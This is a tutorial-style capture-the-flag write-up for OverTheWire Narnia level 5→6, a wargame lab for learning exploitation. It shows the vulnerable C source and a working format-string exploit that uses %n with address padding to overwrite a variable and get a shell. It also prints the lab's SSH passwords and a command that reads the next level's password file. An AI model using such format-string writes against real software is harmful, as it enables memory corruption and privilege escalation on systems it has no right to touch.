---
title: "OverTheWire Narnia — Level 5 → 6"
description: "A step by step tutorial for OverTheWire Narnia Level 5 → 6."
pubDate: "2024-06-24"
slug: "overTheWire-Narnia-Level-5-to-6"
category: "Pwn"
series: "narnia"
seriesOrder: 6
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "format-string", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia6.html"
comments: true
readingTime: 2
---

## Login

Use the password from **Level 4 → 5** (in my run it was `faimahchiy`):

```bash
ssh narnia5@narnia.labs.overthewire.org -p 2226
# password: faimahchiy
````

---

## Task

Binary: **`/narnia/narnia5`**

The program uses **`snprintf`** with user input but doesn’t provide a format string — opening up a **format string vulnerability**.

Goal: overwrite variable **`i`** from `1` to **`500`**.
The program even leaks the address of `i`.

---

## Source Code

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(int argc, char **argv){
    int i = 1;
    char buffer[64];

    snprintf(buffer, sizeof buffer, argv[1]);
    buffer[sizeof(buffer) - 1] = 0;
    printf("Change i's value from 1 -> 500. ");

    if(i==500){
        printf("GOOD\n");
        setreuid(geteuid(), geteuid());
        system("/bin/sh");
    }

    printf("No way...let me give you a hint!\n");
    printf("buffer : [%s] (%d)\n", buffer, strlen(buffer));
    printf("i = %d (%p)\n", i, &i);
    return 0;
}
```

### Key Observations

* `snprintf` directly takes **argv\[1]** as the format string.
* With `%n`, we can write the number of printed characters into an arbitrary memory location.
* Address of `i` is conveniently leaked.

---

## Exploitation Steps

### 1. Confirm vulnerability

```bash
./narnia5 %x.%x.%x
# Change i's value from 1 -> 500...
# buffer : [f7fc5000.30303035.333032e] (26)
# i = 1 (0xffffd6d0)
```

✅ Classic format string issue confirmed.

---

### 2. Locate our write

We want to write **500** into `i` (`0xffffd6d0` in my run).
Trick: prepend the address, then use `%n`.

```bash
./narnia5 $(python3 -c 'print("\xd0\xd6\xff\xff" + "%1$n")')
# segfaults (writes 4 only, because "AAAA" length = 4)
```

So we need **padding**.

---

### 3. Use width specifier to reach 500

Instead of printing just a few chars, we pad output until its length = **500**.

```bash
./narnia5 $(python3 -c 'print("\xd0\xd6\xff\xff" + "%496x%1$n")')
```

---

### 4. Profit

```bash
Change i's value from 1 -> 500. GOOD
whoami
# narnia6
cat /etc/narnia_pass/narnia6
# <next password>
```

---

## Password

From my run:

```
neezoceaeng
```

---

## Quick One-liner

```bash
./narnia5 $(python3 -c 'print("\xd0\xd6\xff\xff" + "%496x%1$n")')
```

---

## Troubleshooting

* **Wrong address?** The leaked `i` may differ each run. Always use the address shown by the program (`i = 1 (0x…)`).
* **Segmentation fault immediately?** Ensure little-endian byte order when injecting address.
* **Not writing 500?** Adjust the padding: `%<value-4>x%1$n`.

---

**Congrats 🎉** You just exploited a **format string vulnerability** to overwrite memory. Onward to **Level 6 → 7**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

